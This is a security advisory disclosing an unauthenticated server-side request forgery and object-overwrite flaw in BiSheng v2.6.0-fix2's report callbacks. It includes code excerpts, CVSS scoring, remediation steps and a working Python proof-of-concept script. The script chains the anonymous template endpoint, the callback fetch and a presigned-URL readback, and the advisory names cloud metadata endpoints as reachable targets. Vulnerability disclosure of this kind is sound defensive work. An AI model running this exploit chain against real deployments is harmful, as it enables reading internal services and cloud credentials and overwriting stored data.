# BiSheng v2.6.0-fix2 unauthenticated report callback SSRF and object overwrite (CWE-918, CVSS 8.2)

## Summary

BiSheng v2.6.0-fix2 exposes two OnlyOffice save callbacks, /api/v1/report/callback and /api/v1/workflow/report/callback, without authentication, and each one fetches an attacker-supplied URL server-side and writes the response body into MinIO object storage under an attacker-influenced key. An unauthenticated remote attacker can call either callback directly, obtain a valid version key from the anonymous /api/v1/report/report_temp endpoint, reach internal HTTP services that the backend can access (including link-local metadata endpoints in cloud deployments), and read the stored response back through a presigned URL. No account, cookie, LLM, or embedding model is required for the report callback chain; the workflow callback write is also anonymous, while reading that object requires authentication.

## Details

Affected product: BiSheng (dataelement/bisheng)
Affected version: v2.6.0-fix2 (verified; earlier 2.x versions were not dynamically tested)
Component: OnlyOffice save callbacks /api/v1/report/callback and /api/v1/workflow/report/callback, plus the report template endpoint /api/v1/report/report_temp
CWE: CWE-918 (primary), CWE-306, CWE-73

ROOT CAUSE

Both routers are mounted under the /api/v1 prefix without a router-level authentication dependency:

    src/backend/bisheng/api/router.py:47
      router = APIRouter(prefix='/api/v1', )

    src/backend/bisheng/api/router.py:58,66
      router.include_router(report_router)
      router.include_router(workflow_router)

The report callback takes only a raw dict and has no user dependency:

    src/backend/bisheng/api/v1/report.py:16-17,30-44
      router = APIRouter(prefix='/report', tags=['report'])
      mino_prefix = 'report/'

      @router.post('/callback')
      async def callback(data: dict):
          status = data.get('status')
          file_url = data.get('url')
          key = data.get('key')
          logger.debug(f'calback={data}')
          if status in {2, 6}:
              # Save Back
              logger.info(f'office_callback url={file_url}')
              file = Requests().get(url=file_url)
              object_name = mino_prefix + key + '.docx'
              minio_client = await get_minio_storage()
              await minio_client.put_object(bucket_name=minio_client.bucket,
                                            object_name=object_name, file=file._content,
                                            content_type='application/vnd.openxmlformats-officedocument.wordprocessingml.document')  # noqa

The workflow callback uses the same pattern:

    src/backend/bisheng/api/v1/workflow.py:125-146
      @router.post('/report/callback', status_code=200)
      async def upload_report_file(
              request: Request,
              data: dict = Body(...)):
          """ office Callback interface save reportTemplate file for the node """
          status = data.get('status')
          file_url = data.get('url')
          key = data.get('key')
          logger.debug(f'callback={data}')
          if status not in {2, 6}:
              # Non-saved callbacks are not processed
              return {'error': 0}
          logger.info(f'office_callback url={file_url}')
          file = Requests().get(url=file_url)
          version_key = key.split('_', 1)[0]

          minio_client = await get_minio_storage()
          object_name = f"workflow/report/{version_key}.docx"
          await minio_client.put_object(
              object_name=object_name, file=file._content, bucket_name=minio_client.bucket,
              content_type='application/vnd.openxmlformats-officedocument.wordprocessingml.document')
          return {'error': 0}

For contrast, the sibling read endpoints in the same files do declare the authentication dependency:

    src/backend/bisheng/api/v1/workflow.py:68-71
      @router.get("/report/file")
      async def get_report_file(
              request: Request,
              login_user: UserPayload = Depends(UserPayload.get_login_user),

Neither callback has such a dependency; the entire injection is data.get('url'), data.get('key'), and data.get('status') from the request body.

The URL is fetched by a wrapper that performs a plain requests.get with no target validation and with default redirect following:

    src/backend/bisheng_langchain/utils/requests.py:25-32
      def get(self, url: str, **kwargs: Any) -> requests.Response:
          """GET the URL and return the text."""
          return requests.get(url,
                              headers=self.headers,
                              auth=self.auth,
                              timeout=self.request_timeout,
                              proxies=None if not self.proxy else {'http': self.proxy, 'https': self.proxy},
                              **kwargs)

Any anonymous caller can obtain a version key for an arbitrary flow id, because the template endpoint has no authentication dependency and creates a database row for an unknown flow id:

    src/backend/bisheng/api/v1/report.py:62-81
      @router.get('/report_temp')
      async def get_template(*, flow_id: str):
          with get_sync_db_session() as session:
              db_report = session.exec(
                  select(Report).where(Report.flow_id == flow_id,
                                       Report.del_yn == 0).order_by(Report.update_time.desc())).first()
          file_url = ''
          if not db_report:
              db_report = Report(flow_id=flow_id)
          elif db_report.object_name:
              minio_client = await get_minio_storage()
              file_url = await minio_client.get_share_link(db_report.object_name, clear_host=False)

          if not db_report.newversion_key or not db_report.object_name:
              version_key = generate_uuid()
              db_report.newversion_key = version_key
              with get_sync_db_session() as session:
                  session.add(db_report)
                  session.commit()
                  session.refresh(db_report)

The response is returned to the caller, including temp_url built with clear_host=False:

    src/backend/bisheng/api/v1/report.py:84-91
      res = {
          'flow_id': flow_id,
          'temp_url': file_url,
          'original_version': db_report.version_key,
          'version_key': version_key,
      }

      return resp_200(res)

The stored object is readable through the deployment's own MinIO proxy route:

    docker/nginx/conf.d/default.conf:65-67
      location ~ ^(/workspace)?/bisheng|/tmp-dir {
          rewrite ^/workspace(/.*)$ $1 break;
          proxy_pass http://minio:9000;

The shipped compose publishes the backend on 7860 and the frontend nginx on 3001:

    docker/docker-compose.yml:86,161
      - "7860:7860"
      - "3001:3001"

The report callback also writes the object before it validates the key. put_object runs at report.py:42-44; the Report lookup follows at report.py:46-52. A key that matches no row therefore still leaves report/<key>.docx in the bucket and then returns HTTP 500 rather than preventing the write.

WHY THIS IS A VULNERABILITY

We tested and rejected the following alternative explanations:

- "The callback is only called by our own OnlyOffice server." The endpoint has no authentication dependency, no shared secret, no signature, and no source-IP restriction, so it cannot distinguish OnlyOffice from any anonymous HTTP client. A POST with no Cookie and no Authorization header returned {"error":0} and caused a server-side fetch.
- "The url is always our own document-store address." The url is taken verbatim from the request body (data.get('url')) and passed to requests.get with no scheme, host, port, IP, or redirect validation. We verified an external marker URL and a redirect chain (302 from the first marker path to a second path); the wrapper does not set allow_redirects, so requests defaults to following redirects, and the final response body was stored.
- "The status field is an access control." The status value is supplied by the same anonymous caller. Values 2 and 6 are the normal save values and reach the sink; status 1 is ignored. We verified that status 1 performed no fetch and left the existing object unchanged. The field distinguishes save states, not callers.
- "The key is an unguessable version key, so the object name is not attacker-controlled." report_temp issues a version key to any anonymous caller for any flow_id and creates the Report row; report.py:40 concatenates the submitted key without splitting or validating it, so the report object name is caller-controlled. The write occurs before the database lookup, so even a key that matches no row creates report/<key>.docx before the request fails.
- "SSRF without a readable response is blind and low impact." The fetched body is persisted (file._content) and report_temp returns a presigned URL for that object with clear_host=False; the object is reachable through the shipped nginx /bisheng proxy (docker/nginx/conf.d/default.conf:65-67), and the recorded run read the exact body back from inside the backend container via the presigned MinIO URL (docker exec <backend> curl http://minio:9000/bisheng/...). The included PoC additionally exercises the nginx /bisheng route. This is full-read SSRF, not blind SSRF.
- "The backend cannot reach sensitive internal targets." The sink accepts any http(s) URL; the reachable set is whatever the backend's network can reach. In container and cloud deployments that includes the Docker bridge gateway and, on cloud instances, the link-local metadata address 169.254.169.254. No allowlist or egress policy constrains the request.

## Proof of Concept

Preconditions:
  - A network-reachable BiSheng v2.6.0-fix2 deployment. The shipped compose publishes the backend on 7860 (docker/docker-compose.yml:86) and the frontend nginx on 3001 (:161). The frontend nginx proxies both /api (default.conf:50-52) and /bisheng (default.conf:65-67), so addressing the deployment through the nginx origin is the simplest single base URL.
  - The backend must be able to reach the host that runs the marker service. In the verified deployment this was host.docker.internal; on a plain Linux host use the host's LAN address, or add host.docker.internal to the backend service and address the marker through it.
  - No account, cookie, or Authorization header is required for the report variant below.
  - No LLM and no embedding model are required. The report callback path is independent of the chat and RAG paths.
  - The workflow callback is also anonymous, but reading the workflow object back requires an authenticated user with view_app/use_app on that workflow; the report variant is the fully anonymous chain.
  - Tested on v2.6.0-fix2 (commit 09b9b4d8). The shipped compose's default image tag is v2.6.0-fix (docker/docker-compose.yml:84 backend, :126 backend_worker, :159 frontend); pin or override it to the fix2 images before reproducing.

Setup (POSIX): export BISHENG_BASE=http://127.0.0.1:3001 export BISHENG_CALLBACK_HOST=host.docker.internal export BISHENG_CALLBACK_PORT=18099
    python3 poc_bisheng_report_callback_ssrf.py

Windows: set BISHENG_BASE=http://127.0.0.1:3001 set BISHENG_CALLBACK_HOST=host.docker.internal set BISHENG_CALLBACK_PORT=18099 python poc_bisheng_report_callback_ssrf.py (PowerShell: $env:BISHENG_BASE="http://127.0.0.1:3001" and likewise for the other two variables.)

If you address the backend directly on 7860 for the API calls, keep the nginx origin as a separate readback base, or read the presigned URL from inside the backend container; the presigned URL is signed for the internal host minio:9000, set by the shipped compose's BS_MINIO_SHAREPOINT (docker/docker-compose.yml:98,138; the code default is 127.0.0.1:9000 in core/config/settings.py:128).

The script uses only the Python standard library and starts a local marker service that returns one fixed benign string. It does not contact any cloud metadata endpoint.

Script:

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 unauthenticated report callback SSRF and object overwrite (CWE-918, CVSS 8.2)
# Dynamically verified 2026-11-21 against BiSheng v2.6.0-fix2.

import json
import os
import secrets
import sys
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib import error, parse, request

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:3001").rstrip("/")
CALLBACK_HOST = os.environ.get("BISHENG_CALLBACK_HOST", "host.docker.internal")
CALLBACK_PORT = int(os.environ.get("BISHENG_CALLBACK_PORT", "18099"))
TOKEN = secrets.token_hex(4)
MARKER = "BISHENG_MARKER_" + TOKEN
FLOW_ID = "bisheng_marker_" + TOKEN
MARKER_PATH = "/marker-" + TOKEN
HITS = []
LOCK = threading.Lock()

class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        path = self.path.split("?", 1)[0]
        with LOCK:
            HITS.append({"path": path, "ua": self.headers.get("User-Agent", "")})
        if path != MARKER_PATH:
            self.send_response(404)
            self.send_header("Content-Length", "0")
            self.end_headers()
            return
        body = MARKER.encode("ascii")
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, fmt, *args):
        return

def api_get(path):
    req = request.Request(BASE + path, method="GET")
    try:
        with request.urlopen(req, timeout=60) as resp:
            return resp.status, resp.read()
    except error.HTTPError as exc:
        return exc.code, exc.read()

def api_post(path, payload):
    data = json.dumps(payload).encode("utf-8")
    req = request.Request(BASE + path, data=data, method="POST")
    req.add_header("Content-Type", "application/json")
    try:
        with request.urlopen(req, timeout=120) as resp:
            return resp.status, resp.read()
    except error.HTTPError as exc:
        return exc.code, exc.read()

def as_json(raw):
    try:
        return json.loads(raw.decode("utf-8", "replace"))
    except Exception:
        return {}

def main():
    server = ThreadingHTTPServer(("0.0.0.0", CALLBACK_PORT), Handler)
    server.daemon_threads = True
    threading.Thread(target=server.serve_forever, daemon=True).start()
    time.sleep(0.5)
    callback_url = "http://%s:%d%s" % (CALLBACK_HOST, CALLBACK_PORT, MARKER_PATH)
    print("[*] marker %s serving %r" % (callback_url, MARKER))

    status, raw = api_get("/api/v1/report/report_temp?flow_id=" + parse.quote(FLOW_ID))
    data = as_json(raw).get("data") or {}
    version_key = data.get("version_key") or ""
    print("[A] anonymous report_temp: HTTP %s version_key=%s" % (status, version_key))
    if not version_key:
        print("[!] no version_key; stop")
        return 2

    with LOCK:
        before = len(HITS)
    status, raw = api_post("/api/v1/report/callback",
                           {"status": 2, "url": callback_url, "key": version_key})
    time.sleep(0.5)
    with LOCK:
        hits = HITS[before:]
    print("[B] anonymous callback: HTTP %s body=%s" % (status, raw[:200]))
    print("    marker hits: %s" % json.dumps(hits))

    status, raw = api_get("/api/v1/report/report_temp?flow_id=" + parse.quote(FLOW_ID))
    temp_url = (as_json(raw).get("data") or {}).get("temp_url") or ""
    print("[C] presigned url: %s" % temp_url[:160])
    ok = False
    if temp_url:
        parsed = parse.urlsplit(temp_url)
        fetch_path = parsed.path
        if parsed.query:
            fetch_path += "?" + parsed.query
        status, body = api_get(fetch_path)
        ok = status == 200 and body == MARKER.encode("ascii")
        print("[C] readback: HTTP %s body=%r match=%s" % (status, body[:120], ok))

    with LOCK:
        before = len(HITS)
    status, raw = api_post("/api/v1/report/callback",
                           {"status": 1, "url": callback_url, "key": version_key})
    time.sleep(0.3)
    with LOCK:
        delta = len(HITS) - before
    print("[D] negative status=1: HTTP %s body=%s marker_delta=%d" % (status, raw[:120], delta))

    print("[*] expected: A returns 200 with a version_key; B returns {\"error\":0} and one marker")
    print("    hit with a python-requests User-Agent; C returns 200 and the exact marker body;")
    print("    D makes zero new marker requests and leaves the stored object unchanged.")
    print("[*] cleanup:")
    print("    SQL: DELETE FROM bisheng.t_report WHERE flow_id='%s';" % FLOW_ID)
    print("    MinIO: remove report/%s.docx from the bisheng bucket." % version_key)
    return 0 if ok else 1

if __name__ == "__main__":
    sys.exit(main())
```

Expected result:
  - A returns HTTP 200 and a non-empty version_key for a flow id that did not exist before; the backend creates a t_report row for it.
  - B returns HTTP 200 with {"error":0}; the marker service records exactly one GET for the marker path, with a python-requests User-Agent, showing that the fetch came from the backend and not from the local script.
  - C returns HTTP 200 and the body is exactly BISHENG_MARKER_<token>; the same body is stored as report/<version_key>.docx in the bisheng bucket and served through the presigned URL.
  - D returns HTTP 200 with {"error":0}, performs no fetch (marker count is unchanged), and does not overwrite the stored object.
  - In the 2026-11-21 verification run on v2.6.0-fix2, the dynamic cases produced: an anonymous report_temp version_key; an anonymous callback that stored a 23-byte object report/<key>.docx (etag 8dff8c3e...) and one marker hit with User-Agent python-requests/2.32.5; a readback matching the stored body exactly; a status=1 negative with zero marker hits and an unchanged object etag; a status=6 redirect case whose 302 was followed (two marker hits) and whose final body was stored; and an anonymous workflow callback that stored workflow/report/<key>.docx (26 bytes) while the workflow read endpoint returned 401 anonymously. A second independent run with a different marker and port reproduced all findings. Cleanup restored the baseline: t_report 0, flow 0, flowversion 5, knowledge 0, knowledgefile 0, auditlog 10, llm_server 1, llm_model 1, tenant_system_model_config 1, user 1; nine thumbnail objects remained and no report objects; the marker ports were closed. Your run will produce its own UUIDs, marker body, object size, and etag.

Cleanup:
  - Delete the t_report row created by report_temp for the marker flow id.
  - Delete report/<version_key>.docx from the bisheng bucket.
  - Stop the marker service (the script exits, or close the process).
  - No business object is modified: the only writes are a new Report row, one new report object, and the normal audit rows for the callback.

## Impact

Vulnerability class: server-side request forgery (CWE-918) through an unauthenticated critical function (CWE-306), combined with external control of the stored object name (CWE-73).

Who is affected: deployments that expose the /api/v1 surface through the shipped nginx or directly on the backend port, using the shipped compose's BS_MINIO_SHAREPOINT=minio:9000 (docker/docker-compose.yml:98,138; the code default in core/config/settings.py:128 is 127.0.0.1:9000). The report chain requires no account, no LLM, and no embedding model. The workflow write chain is anonymous as well, but reading the resulting object requires an authenticated user with access to that workflow. The anonymous report_temp endpoint supplies the version key used by the main chain.

Attacker capabilities:
  - Cause the backend to issue arbitrary HTTP GET requests to hosts reachable from the backend network, including internal services and, on cloud instances, the link-local metadata service.
  - Read the fetched response back through the presigned URL returned by report_temp; this is full-read SSRF, not blind SSRF.
  - Create arbitrary objects under the report/ prefix using a caller-chosen key (the report key is not split or validated), and under workflow/report/ for the workflow variant (truncated at the first underscore).
  - Overwrite an existing report object when its key is known, because the write happens before the database lookup and the object name is derived from the submitted key.
  - Consume object storage by repeatedly invoking the callback with large responses and new keys.

CVSS 3.1: 8.2 (High) - CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N
  AV:N  the callbacks are reachable through the published backend and nginx
  AC:L  two unauthenticated HTTP requests; the version key is issued by the server, and no special condition is needed
  PR:N  no credentials, cookie, or Authorization header is used
  UI:N  no other user interaction is required
  S:U   the backend and the stored report data are in the same deployment security scope; the SSRF crosses to internal services, which is scored separately in the S:C alternative below
  C:H   the attacker reads responses from internal services and reads the stored object back through a presigned URL
  I:L   the attacker creates objects under a fixed prefix and overwrites an existing report object only when its key is known
  A:N   the attack does not stop the service; storage exhaustion is possible but was not demonstrated

Alternative scoring:
  - If the response readback is discounted and the primitive is treated as blind SSRF plus the limited object write, C:N/I:L/A:N gives 5.3 (Medium): CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:L/A:N. The verified readback makes C:H the applicable assessment.
  - If only the readback is counted and the object write is ignored (a read-only SSRF), C:H/I:N/A:N gives 7.5 (High): CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N.
  - If overwriting another user's report object is accepted as a full integrity impact, I:H gives 9.1 (Critical): CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N.
  - If the internal network is treated as a separate security scope from the public API, S:C gives 9.3 (Critical): CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N.
  - If storage exhaustion is counted as an availability impact, A:L gives 8.6 (High): CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:L.
  - If the attacker must already know a reachable internal host or a target report key, AC:H gives 6.5 (Medium): CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:L/A:N. The lack of any URL allowlist makes AC:L the primary assessment.

## Affected products

| Field | Value |
|------|------|
| **Vendor** | `dataelement` |
| **Product** | `BiSheng` (`dataelement/bisheng`) |
| **Affected versions** | `2.6.0-fix2` (verified; commit `09b9b4d8`, GitHub Release 2026-08-11). Earlier 2.x versions were not dynamically tested. |
| **Patched versions** | None identified within the tested 2.6.x scope; v3.0.x was not tested for this issue. |

The current default-branch `SECURITY.md` (September 2026) lists 3.0.x as the current release line and states that 2.6.x receives critical fixes only. The v2.6.0-fix2 tag itself ships a November 2024 `SECURITY.md` (14 business days, a 90-day window, and an "All other versions" unsupported table); the current default-branch policy is the one displayed on the project's private report form and is the policy this report is filed under.

The 2.6.x line receives critical fixes only; this report is provided for the maintainers' assessment and does not assert a backport obligation.

## Severity

| Field | Value |
|------|------|
| **Severity** | `High` |
| **Vector string** | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N` |
| **Score** | `8.2` |

Computed with the official FIRST CVSS v3.1 formula: ISS = 1-(1-0.56)(1-0.22)(1-0.00) = 0.656800; Impact (S:U) = 6.42 x 0.656800 = 4.216656; Exploitability = 8.22 x 0.85 x 0.77 x 0.85 x 0.85 = 3.887043; Base = roundup(4.216656 + 3.887043) = 8.2.

## Remediation

1. Authenticate both OnlyOffice callbacks with a shared secret or a signed token issued when the editor session is created, and reject requests that do not carry it; do not rely on network location alone.
2. Validate the outbound URL: allow only http and https, resolve the host and reject loopback, private, link-local, and cloud metadata ranges, re-validate every redirect, and disable redirects for this fetch.
3. Do not derive the object name from the request key. Resolve the Report or workflow version first, verify that the key belongs to it, and write to a server-derived object name; reject keys containing path separators or dot segments.
4. Apply the same authentication and URL validation to /api/v1/workflow/report/callback and verify that the version_key belongs to a workflow the caller may write.
5. Add authentication and object-level authorization to /api/v1/report/report_temp so that an anonymous caller cannot create Report rows or obtain version keys for arbitrary flow ids.
6. Restrict the callback paths at the gateway or network layer until the fix is deployed.

## Weaknesses

| # | CWE | Name | Rationale |
|:--:|------|------|-----------|
| 1 (primary) | CWE-918 | Server-Side Request Forgery | Primary weakness: the root cause described in Details. |
| 2 | CWE-306 | Missing Authentication for Critical Function | Secondary classification supported by the same chain. |
| 3 | CWE-73 | External Control of File Name or Path | Secondary classification supported by the same chain. |

## Timeline

| Date | Event |
|------|-------|
| 2026-11-21 | Dynamically verified against v2.6.0-fix2 |
| 2026-11-25 | Reported privately to the vendor (GitHub Security Advisory GHSA-wj8m-h6cf-527j) |
| 2026-12-10 | This advisory published (vendor's 10-business-day response window expired 2026-12-09 with no response) |
| 2026-12-10 | Reported to the vendor (public GitHub issue [#2948](https://github.com/dataelement/bisheng/issues/2948)) |

## Credit

Discovered and documented by Yongbo Yu ([ybyu-ieu](https://github.com/ybyu-ieu)).
